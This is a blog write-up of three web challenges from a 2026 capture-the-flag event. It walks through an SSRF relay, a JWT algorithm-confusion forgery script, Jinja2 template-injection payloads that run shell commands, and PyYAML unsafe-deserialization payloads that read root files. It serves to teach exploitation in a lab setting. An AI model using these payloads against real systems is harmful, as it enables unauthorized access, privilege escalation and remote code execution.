---
layout: post
title:  "Web Challenges"
date:   2026-11-24 01:30:00 -0400
author: uzi
tags: [CTF]
permalink: /red-reaper-ctf-2026-web/
---
* TOC
{:toc}
{% raw %}

## BOO!

**Category**: web

**Author**: 0xL4!TH

**Description**: In October 1998, subterranean research facility BLACKWOOD-13 went dark, leaving only an eerie URL inspection service responding to the outside world. Probe the inspection engine, bypass perimeter network restrictions to reach the isolated internal core, and retrieve the classified containment flag. 

I went to the challenge site and on the page I am given three targets:
```shell
http://gateway.blackwood13.local/status
http://sensor-01.blackwood13.local/
http://internal-core.blackwood13.local/dashboard (marked as blocked)
```

First I made a request to `http://gateway.blackwood13.local/status` and it responded with this:
```json
{
  "system": "BLACKWOOD-13 EXTERNAL GATEWAY NODE",
  "operating_mode": "EMERGENCY_BROADCAST_STANDBY",
  "incident_date": "October 31, 1998",
  "assigned_zone": "Sub-Level 1 Perimeter",
  "public_endpoints": [
    "/status",
    "/ping",
    "/relay?target=<url>  (Inter-facility routing relay service)"
  ],
  "infrastructure_notice": "NOTICE: In accordance with containment directive 98-OMEGA, internal laboratory systems have been isolated from external DNS. Direct routing to internal-core.blackwood13.local is blocked at the perimeter firewall."
}
```

`/relay?target=<url>` looks like an easy way to redirect to the blocked target. 

I made a request to `http://gateway.blackwood13.local/relay?target=http://internal-core.blackwood13.local/dashboard`. It responds with this:
```json
{
  "title": "BLACKWOOD-13 CORE RESEARCH INTRANET",
  "classification": "TOP SECRET // FACILITY EVACUATION IN PROGRESS",
  "last_active_terminal": "1998-10-31 03:14:00 EST",
  "facility_alert": "CONTAINMENT BREACH IN SUB-LEVEL 4. ALL RESEARCHERS REPORT TO SURFACE AIRLOCK.",
  "intranet_endpoints": [
    {
      "path": "/maintenance",
      "purpose": "Subsystem diagnostics, emergency power, and override token ledger"
    },
    {
      "path": "/telemetry",
      "purpose": "Radio-telescope resonance recordings and acoustic transcripts"
    },
    {
      "path": "/archive/containment-98",
      "purpose": "PROJECT BOO! — Primary Experimental Research Archive (LOCKED)"
    }
  ]
}
```

I made a request to `http://gateway.blackwood13.local/relay?target=http://internal-core.blackwood13.local/maintenance`. Response:
```json
{
  "system": "FACILITY SUBSYSTEM DIAGNOSTICS & OVERRIDE REGISTRY",
  "chamber_pressure": "UNSTABLE (NEGATIVE PRESSURE DETECTED)",
  "containment_field": "COLLAPSED AT 03:12:44",
  "transmitter_status": "EMITTING AT FULL AMPLITUDE",
  "maintenance_log": [
    "[02:45:11] Dr. Aris: The signal is not reflection or noise. It anticipated our probe.",
    "[03:00:22] Chamber acoustic barriers compromised. Evacuation sirens initiated.",
    "[03:08:15] Security Officer Vane sealed Level-4 doors. Primary research vault locked.",
    "[03:11:50] Emergency maintenance override token generated: token=signal_amber_13",
    "[03:13:01] Token allows single-operator decryption at: /archive/containment-98?token=signal_amber_13"
  ],
  "lockdown_parameters": {
    "vault_endpoint": "/archive/containment-98",
    "required_credential": "token=signal_amber_13"
  }
}
```

Finally request `http://gateway.blackwood13.local/relay?target=http://internal-core.blackwood13.local/archive/containment-98?token=signal_amber_13`. Response:
```json
{
  "status": "SUCCESS — CLASSIFIED ARCHIVE UNLOCKED",
  "project": "BOO!",
  "facility": "BLACKWOOD-13 RESEARCH FACILITY",
  "classification_level": "LEVEL-5 TOP SECRET",
  "incident_date": "October 31, 1998",
  "lead_researcher": "Dr. Evelyn Aris (STATUS: MISSING)",
  "executive_summary": "Project BOO! was chartered to harness extra-dimensional resonance using subterranean acoustic transmitters. On October 31, 1998, resonance achieved critical frequency at 1420.405 MHz. The signal established two-way cognitive coupling with the facility operatives.",
  "containment_failure_report": "The facility perimeter is irrevocably breached. To permanently seal the transmitter and terminate the carrier transmission, the following emergency cryptographic authorization clearance must be transmitted to the central terminal:",
  "clearance_flag": "RxR{42fae8ab-0aba-4f8b-a4f6-55540223afe3}",
  "action_required": "Enter the clearance flag into the monitoring terminal to contain Project BOO!."
}
```

`RxR{42fae8ab-0aba-4f8b-a4f6-55540223afe3}`

___

## ChainExtend

**Category**: web

**Author**: 0xL4!TH

**Description**: Containment cell Sector09 has been breached, and the automated defense grid is running on auxiliary power. Intelligence suggests the security team left staging documentation exposed during their emergency evacuation.

Infiltrate the quarantine vault, forge clearance through the compromised cryptographic gatekeeper, elevate your operator privileges, and exploit the unconstrained audit runner to extract the classified flag file. 

Going to the challenge site:

![Alt text](/images/redweb1.png)

I checked `robots.txt`:
```shell
curl https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/robots.txt  
User-agent: *  
Disallow: /dev-portal/  
Disallow: /api/internal/
```

Looking at `/dev-portal`:

![Alt text](/images/redweb2.png)

I logged in with the credentials `alice@vaultsync.io:Password123!`:

![Alt text](/images/redweb3.png)

This just shows what the site looks like. It shows me as admin with access to the admin panel because I already took the steps needed to fully exploit the site.

At first I was given a jwt that decoded to this:
```shell
{
  "alg": "RS256",
  "typ": "JWT"
}
{
  "sub": "d889755c-70fc-445d-84df-4bb520042402",
  "email": "alice@vaultsync.io",
  "role": "user",
  "workspace_id": "3b7fe1a8-627e-40a8-961c-6b6909c913a8",
  "iat": 1795784773,
  "exp": 1795813573,
  "aud": "vaultsync-app",
  "iss": "vaultsync-api"
}
```

There was a hint about algorithm confusion so I checked `/.well-known/jwks.json` and got something back:
```shell
curl https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/.well-known/jwks.json > jwks.json  
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current  
Dload  Upload   Total   Spent    Left  Speed  
100   436  100   436    0     0    721      0 --:--:-- --:--:-- --:--:--   721

cat jwks.json  
{"keys":[{"kty":"RSA","n":"kwE-5gVgI8GQJ6elT6osr-qwCKgA80m3WI3PEdIFpuVhAWmcKKwhhI3r5wpf6FapgmhsoQ5UKc9NHrK49HQY_ZmPKjYZ9ms6R4tjGHOIuwAEkf8DTPxKiSStzxDJtavaWdewd7TmPNDfV7TGDzmVlKBMZjg6GBSsMXCOPO44EWgFYXRq9_g8gKMZd3u1dpVE1z-05MbKs3fbD05Dt3XcWfgTVzAlt_kmOGHqh2vLwdeRtDkA00k5c7N7TyytzBxwFgWYF3YvmsKQvDNC5E_vaPs_RKmWKiOhYjqdnj7tRtPVjGHh98h6NHCIowEVWgWEzZ9H0UN3qEXGEy1rHoC0pQ","e":"AQAB","use":"sig","alg":"RS256","kid":"vaultsync-2024-01"}]}
```

I was able to use python to convert this to the servers RSA public key:
```python
import json, base64  
from cryptography.hazmat.primitives.asymmetric import rsa  
from cryptography.hazmat.primitives import serialization  
 
with open('jwks.json') as f:  
	jwks = json.load(f)  
 
key = jwks['keys'][0]  
# base64url decode with padding  
n_b64 = key['n'] + '=='  
e_b64 = key['e'] + '=='  
n = int.from_bytes(base64.urlsafe_b64decode(n_b64), 'big')  
e = int.from_bytes(base64.urlsafe_b64decode(e_b64), 'big')  
 
pub = rsa.RSAPublicNumbers(e, n).public_key()  
pem = pub.public_bytes(  
	encoding=serialization.Encoding.PEM,  
	format=serialization.PublicFormat.SubjectPublicKeyInfo  
).decode()  
 
print(pem)
```

Output:
```shell
-----BEGIN PUBLIC KEY-----  
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAkwE+5gVgI8GQJ6elT6os  
r+qwCKgA80m3WI3PEdIFpuVhAWmcKKwhhI3r5wpf6FapgmhsoQ5UKc9NHrK49HQY  
/ZmPKjYZ9ms6R4tjGHOIuwAEkf8DTPxKiSStzxDJtavaWdewd7TmPNDfV7TGDzmV  
lKBMZjg6GBSsMXCOPO44EWgFYXRq9/g8gKMZd3u1dpVE1z+05MbKs3fbD05Dt3Xc  
WfgTVzAlt/kmOGHqh2vLwdeRtDkA00k5c7N7TyytzBxwFgWYF3YvmsKQvDNC5E/v  
aPs/RKmWKiOhYjqdnj7tRtPVjGHh98h6NHCIowEVWgWEzZ9H0UN3qEXGEy1rHoC0  
pQIDAQAB  
-----END PUBLIC KEY-----
```

Then I needed to use python again to manually construct the token (PyJWT refuses to HMAC a PEM key. The vulnerable server doesnt and it accepts `HS256` and uses the public key as the HMAC secret so the forged signature validates:
```python
import json, base64, hmac, hashlib  
 
def b64url(data: bytes) -> str:  
	return base64.urlsafe_b64encode(data).rstrip(b'=').decode()  
 
# one trailing newline after END line  
pem = """-----BEGIN PUBLIC KEY-----  
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAkwE+5gVgI8GQJ6elT6os  
r+qwCKgA80m3WI3PEdIFpuVhAWmcKKwhhI3r5wpf6FapgmhsoQ5UKc9NHrK49HQY  
/ZmPKjYZ9ms6R4tjGHOIuwAEkf8DTPxKiSStzxDJtavaWdewd7TmPNDfV7TGDzmV  
lKBMZjg6GBSsMXCOPO44EWgFYXRq9/g8gKMZd3u1dpVE1z+05MbKs3fbD05Dt3Xc  
WfgTVzAlt/kmOGHqh2vLwdeRtDkA00k5c7N7TyytzBxwFgWYF3YvmsKQvDNC5E/v  
aPs/RKmWKiOhYjqdnj7tRtPVjGHh98h6NHCIowEVWgWEzZ9H0UN3qEXGEy1rHoC0  
pQIDAQAB  
-----END PUBLIC KEY-----  
"""  
 
header = {"alg": "HS256", "typ": "JWT", "kid": "vaultsync-2024-01"}  
payload = {  
	"sub":          "d889755c-70fc-445d-84df-4bb520042402",  
	"email":        "alice@vaultsync.io",  
	"role":         "admin",  
	"workspace_id": "3b7fe1a8-627e-40a8-961c-6b6909c913a8",  
	"iat":          1795784773,  
	"exp":          1999999999,  
	"aud":          "vaultsync-app",  
	"iss":          "vaultsync-api",  
}  
 
h = b64url(json.dumps(header, separators=(',',':')).encode())  
p = b64url(json.dumps(payload, separators=(',',':')).encode())  
signing_input = f"{h}.{p}".encode()  
 
secret = pem.encode()   # public key as HMAC secret!! (not safe lol) 
sig = hmac.new(secret, signing_input, hashlib.sha256).digest()  
 
token = f"{h}.{p}.{b64url(sig)}"  
print(token)
```

I run this script and it outputs my new jwt which decoded accordingly:
```shell
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "vaultsync-2024-01"
}
{
  "sub": "d889755c-70fc-445d-84df-4bb520042402",
  "email": "alice@vaultsync.io",
  "role": "admin",
  "workspace_id": "3b7fe1a8-627e-40a8-961c-6b6909c913a8",
  "iat": 1795784773,
  "exp": 1999999999,
  "aud": "vaultsync-app",
  "iss": "vaultsync-api"
}
```

I set the token to a variable to more easily make curl requests now:
```shell
FORGED='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6InZhdWx0c3luYy0yMDI0LTAxIn0.eyJzdWIiOiJkODg5NzU1Yy03MGZjLTQ0NWQtODRkZi00YmI1MjAwNDI0MDIiLCJlbWFpbCI6ImFsaWNlQHZhdWx0c3luYy5pbyIsInJvbGUiOiJhZG1pbiIsIndvcmtzcGFjZV9pZCI6IjNiN2ZlMWE4LTYyN2UtNDBhOC05NjFjLTZiNjkwOWM5MTNhOCIsImlhdCI6MTc5NTc4NDc3MywiZXhwIjoxOTk5OTk5OTk5LCJhdWQiOiJ2YXVsdHN5bmMtYXBwIiwiaXNzIjoidmF1bHRzeW5jLWFwaSJ9.O3ZrP370m8NOqZgJHdR2CGGMU1yQ45MnBSXETcPyg-A'
```

I remembered from `/dev-portal` that I can make this request:
```shell
For internal profile sync scripts, refer to the PATCH /api/internal/users/{id}/profile service.
```

I made the curl request with the forged token (setting the jwt in my browser was not enough):
```shell
curl -i -X PATCH -H "Authorization: Bearer $FORGED" -H "Content-Type: application/json" -d '{"role":"admin"}' https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/api/internal/users/d889755c-70fc-445d-84df-4bb520042402/profile
```

Response:
```shell
{"id":"d889755c-70fc-445d-84df-4bb520042402","email":"alice@vaultsync.io","name":"Admin","role":"admin","workspace_id":"3b7fe1a8-627e-40a8-961c-6b6909c913a8","is_active":true,"metadata":{"department":"Engineering","title":"Senior Engineer","phone":"+1-555-0101"}}
```
Now I can see I am an admin! 

I requested `/api/documents` to confirm I am an admin and get a real document UUID:
```shell
curl -H "Authorization: Bearer $FORGED" https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/api/documents | jq  
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current  
Dload  Upload   Total   Spent    Left  Speed  
100  2556    0  2556    0     0   4164      0 --:--:-- --:--:-- --:--:--  4162  
{
    "documents": [
        {
            "id": "4f0e5f27-784d-4169-a5e1-907916a5beb5",
            "title": "Q4 2024 Engineering Roadmap",
            "doc_type": "roadmap",
            "is_confidential": false,
            "tags": [
                "engineering",
                "roadmap",
                "Q4",
                "2024"
            ],
            "version": 1,
            "created_at": "2026-11-27 13:02:10",
            "updated_at": "2026-11-27 13:02:10",
            "workspace_id": "3b7fe1a8-627e-40a8-961c-6b6909c913a8",
            "owner_name": "Admin",
            "owner_email": "alice@vaultsync.io",
            "workspace_name": "Acme Corp"
        },
        {
            "id": "78374a40-58bf-497b-9f8b-57bb35f7de35",
            "title": "Vendor NDA — DataStream Analytics",
            "doc_type": "legal",
            "is_confidential": true,
            "tags": [
                "NDA",
                "legal",
                "vendor",
                "confidential"
            ],
            "version": 1,
            "created_at": "2026-11-27 13:02:10",
            "updated_at": "2026-11-27 13:02:10",
            "workspace_id": "3b7fe1a8-627e-40a8-961c-6b6909c913a8",
            "owner_name": "Admin",
            "owner_email": "alice@vaultsync.io",
            "workspace_name": "Acme Corp"
        },
        {
            "id": "fdfed34b-c3ea-469d-a193-600c42d880f5",
            "title": "System Architecture Overview v3",
            "doc_type": "technical",
            "is_confidential": false,
            "tags": [
                "architecture",
                "technical",
                "infrastructure"
            ],
            "version": 1,
            "created_at": "2026-11-27 13:02:10",
            "updated_at": "2026-11-27 13:02:10",
            "workspace_id": "3b7fe1a8-627e-40a8-961c-6b6909c913a8",
            "owner_name": "Admin",
            "owner_email": "alice@vaultsync.io",
            "workspace_name": "Acme Corp"
        },
        {
            "id": "040a52d5-6170-4d7f-b08d-ad313286d42f",
            "title": "Annual Compliance Report FY2024",
            "doc_type": "compliance",
            "is_confidential": true,
            "tags": [
                "compliance",
                "audit",
                "FY2024",
                "SOC2"
            ],
            "version": 1,
            "created_at": "2026-11-27 13:02:10",
            "updated_at": "2026-11-27 13:02:10",
            "workspace_id": "b66f8d6a-422c-4de0-9753-8e78479131c1",
            "owner_name": "Bob Martinez",
            "owner_email": "bob@vaultsync.io",
            "workspace_name": "Globex Inc"
        },
        {
            "id": "1c784c75-79a9-4fb9-9471-65e03482fabc",
            "title": "Employee Handbook — Remote Work Policy",
            "doc_type": "policy",
            "is_confidential": false,
            "tags": [
                "HR",
                "policy",
                "remote-work",
                "employee"
            ],
            "version": 1,
            "created_at": "2026-11-27 13:02:10",
            "updated_at": "2026-11-27 13:02:10",
            "workspace_id": "b66f8d6a-422c-4de0-9753-8e78479131c1",
            "owner_name": "Bob Martinez",
            "owner_email": "bob@vaultsync.io",
            "workspace_name": "Globex Inc"
        },
        {
            "id": "14037aea-bb87-4906-84a9-6da2a7f46e5c",
            "title": "VaultSync Platform Security Assessment — CONFIDENTIAL",
            "doc_type": "security",
            "is_confidential": true,
            "tags": [
                "security",
                "audit",
                "internal",
                "confidential"
            ],
            "version": 1,
            "created_at": "2026-11-27 13:02:10",
            "updated_at": "2026-11-27 13:02:10",
            "workspace_id": "fe9c9d60-13c8-45b4-b929-3775e0f229e6",
            "owner_name": "System Administrator",
            "owner_email": "admin@vaultsync.io",
            "workspace_name": "VaultSync Internal"
        }
    ],
    "pagination": {
        "page": 1,
        "limit": 20,
        "total": 6,
        "pages": 1
    }
}
```

Set a UUID:
```shell
DOC=4f0e5f27-784d-4169-a5e1-907916a5beb5
```

My first request looked like this so I knew I had to set this:
```shell
curl -s -X POST -H "Authorization: Bearer $FORGED" -H "Content-Type: application/json" -d '{"document_id":"doc_a1b2c3d4","template":"{{7*7}}","output_format":"text"}' https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/api/audit/report  
{"error":"documentId and template are required"}
```

From `/js/app.js` I found `/api/audit/report`. Finally I tested this endpoint for SSTI as admin:
```shell
curl -s -X POST -H "Authorization: Bearer $FORGED" -H "Content-Type: application/json" -d "{\"documentId\":\"$DOC\",\"template\":\"{{7*7}}\",\"output_format\":\"text\"}" https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/api/audit/report  
{"report_id":"c7745300-1029-4dc2-b109-ee140936feea","document_id":"4f0e5f27-784d-4169-a5e1-907916a5beb5","generated_at":"2026-11-27T13:59:11.578Z","rendered":"49"}
```

I got back `49`! It works. I confirmed RCE with the `id` command:
```shell
curl -s -X POST -H "Authorization: Bearer $FORGED" -H "Content-Type: application/json" -d "{\"documentId\":\"$DOC\",\"template\":\"{{ cycler.__init__.__globals__.os.popen('id').read() }}\",\"output_format\":\"text\"}" https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/api/audit/report  
{"report_id":"7c663acc-b7d4-4255-a178-a5a951f4dcb9","document_id":"4f0e5f27-784d-4169-a5e1-907916a5beb5","generated_at":"2026-11-27T14:00:07.408Z","rendered":"uid=100(vaultsync) gid=101(vaultsync) groups=101(vaultsync),101(vaultsync)\n"}
```

After looking around the server I found the flag in `/run/secrets/flag`:
```shell
curl -s -X POST -H "Authorization: Bearer $FORGED" -H "Content-Type: application/json" -d "{\"documentId\":\"$DOC\",\"template\":\"{{ cycler.__init__.__globals__.os.popen('cat /run/secrets/flag').read() }}\",\"output_format\":\"text\"}" https://7eb0a68e-42e7-4206-beec-68761a96ea4d.redx.site/api/audit/report  
{"report_id":"68fc9792-bf31-4089-bde9-091b7b4db191","document_id":"4f0e5f27-784d-4169-a5e1-907916a5beb5","generated_at":"2026-11-27T14:03:32.007Z","rendered":"RxR{cf4f22ca-f271-4e0f-8770-5e730116b344}\n"}
```

`RxR{cf4f22ca-f271-4e0f-8770-5e730116b344}`

___

## PyTraix

**Category**: web

**Author**: 0xL4!TH

**Description**: The next-generation event infrastructure platform, PyTraix, has suffered a critical security breach by the ShadowByte Collective. Network sensors have intercepted strange encrypted communications flooding the gateway.

Can you inspect the traffic, trace the compromised configuration ingestion pipeline, escalate your privileges to root, and recover the protected system flag? 

I open the website and find this message:
```shell
CRITICAL CVE DETECTED // LEVEL 5 EXPLOIT
PYTRAIX CORE COMPROMISED
[ACTOR: SHADOWBYTE COLLECTIVE // APT-26]
SECURITY BREACH CONFIRMED

Your PyTraix cloud deployment has suffered an unauthenticated deserialization breach. We have gained arbitrary execution access across your cluster.
EXPOSED: 25,847 user identities, ticketing ledgers, API keys, and elevated system privileges.

TIME REMAINING BEFORE PUBLIC DATA DUMP:

06 DAYS: 23 HOURS : 45 MIN : 06 SEC

🎯 OUR DEMANDS:

    Public acknowledgment of the PyTraix deserialization vulnerability
    Auditing of all configuration and parser ingestion endpoints
    Revocation of dangerous SUID system binary permissions

INTERCEPTED ADVERSARY TRANSMISSION

"Your configurations are exposed. Your favorite Python parser is not as safe as you thought. Administrators should inspect their configuration endpoints... especially those processing structured YAML formats."

— ShadowByte Collective

* CTF Challenge: Inspect intercepted traffic, exploit YAML RCE on /config, escalate privileges and retrieve /root/flag.txt.
```

I checked `robots.txt`:
```shell
curl https://c52d0030-2bc0-4f96-9a61-87d7a6b727dc.redx.site/robots.txt  
User-agent: *  
Disallow: /admin/  
Disallow: /config  
Disallow: /api/internal/  
Disallow: /.git/  
Disallow: /backup/  
  
# PyTraix Platform - Please crawl responsibly
```
All of these endpoints responded with the same page. 

I made an empty post request to `/config`:
```http
POST /config HTTP/2
Host: c52d0030-2bc0-4f96-9a61-87d7a6b727dc.redx.site
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Dnt: 1
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

Response:
```shell
HTTP/2 400 Bad Request
Date: Fri, 27 Nov 2026 16:03:12 GMT
Content-Type: application/json
Content-Length: 148
Access-Control-Allow-Origin: *
Server: cloudflare
Cf-Cache-Status: DYNAMIC
Strict-Transport-Security: max-age=15552000; includeSubDomains; preload
X-Content-Type-Options: nosniff
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=17,cfOrigin;dur=372
Alt-Svc: h3=":443"; ma=86400

{
  "content_type": "application/x-yaml or text/yaml",
  "error": "No configuration was provided",
  "expected_format": "YAML configuration data"
}
```

I looked into getting RCE through PyYAML here: [https://hacktricks.wiki/en/pentesting-web/deserialization/python-yaml-deserialization.html](https://hacktricks.wiki/en/pentesting-web/deserialization/python-yaml-deserialization.html) 

At first I wasnt able to see the output of commands. I confirmed code was executing like this:
```shell
time curl -s -X POST https://c52d0030-2bc0-4f96-9a61-87d7a6b727dc.redx.site/config -H "Content-Type: application/x-yaml" --data-binary $'!!python/object/apply:subprocess.check_output [["sleep","8"]]'  
{  
  "config_type": "<class 'bytes'>",  
  "loader": "UnsafeLoader",  
  "parser": "PyYAML",  
  "status": "Configuration loaded successfully",  
  "warning": "System updated... everything okay?"  
}  
  
real    0m8.913s  
user    0m0.030s  
sys     0m0.019s
```

`sleep 8` caused the response to be delayed by 8 seconds. 

I was able to get visible output by forcing an exception that includes the command output in the error message:
```shell
cat > payload.yml <<'EOF'  
!!python/object/apply:builtins.int  
- !!python/object/apply:subprocess.check_output  
  - ["id"]  
EOF

curl -s -X POST https://c52d0030-2bc0-4f96-9a61-87d7a6b727dc.redx.site/config -H "Content-Type: application/x-yaml" --data-binary @payload.yml  
{  
  "error": "Error processing configuration: invalid literal for int() with base 10: b'uid=1000(pytraix) gid=1000(pytraix) euid=0(root) groups=1000(pytraix),27(sudo)\\n'",  
  "hint": "Error during deserialization of Python objects",  
  "parser": "PyYAML UnsafeLoader"  
}
```
`euid=0(root)` means the process executing the YAML is already running with effective root privileges.

I got the flag like this:
```shell
cat > payload.yml <<'EOF'
!!python/object/apply:builtins.int  
- !!python/object/apply:subprocess.check_output  
  - ["cat", "/root/flag.txt"]  
EOF

curl -s -X POST https://c52d0030-2bc0-4f96-9a61-87d7a6b727dc.redx.site/config -H "Content-Type: application/x-yaml" --data-binary @payload.yml  
{  
  "error": "Error processing configuration: invalid literal for int() with base 10: b'RxR{bda616c0-cc51-45cb-a57e-f42980483e65}\\n'",  
  "hint": "Error during deserialization of Python objects",  
  "parser": "PyYAML UnsafeLoader"  
}
```

The `int()` exception trick works because `int(b'...')` raises `ValueError` whose message includes the raw bytes!

`RxR{bda616c0-cc51-45cb-a57e-f42980483e65}`

{% endraw %}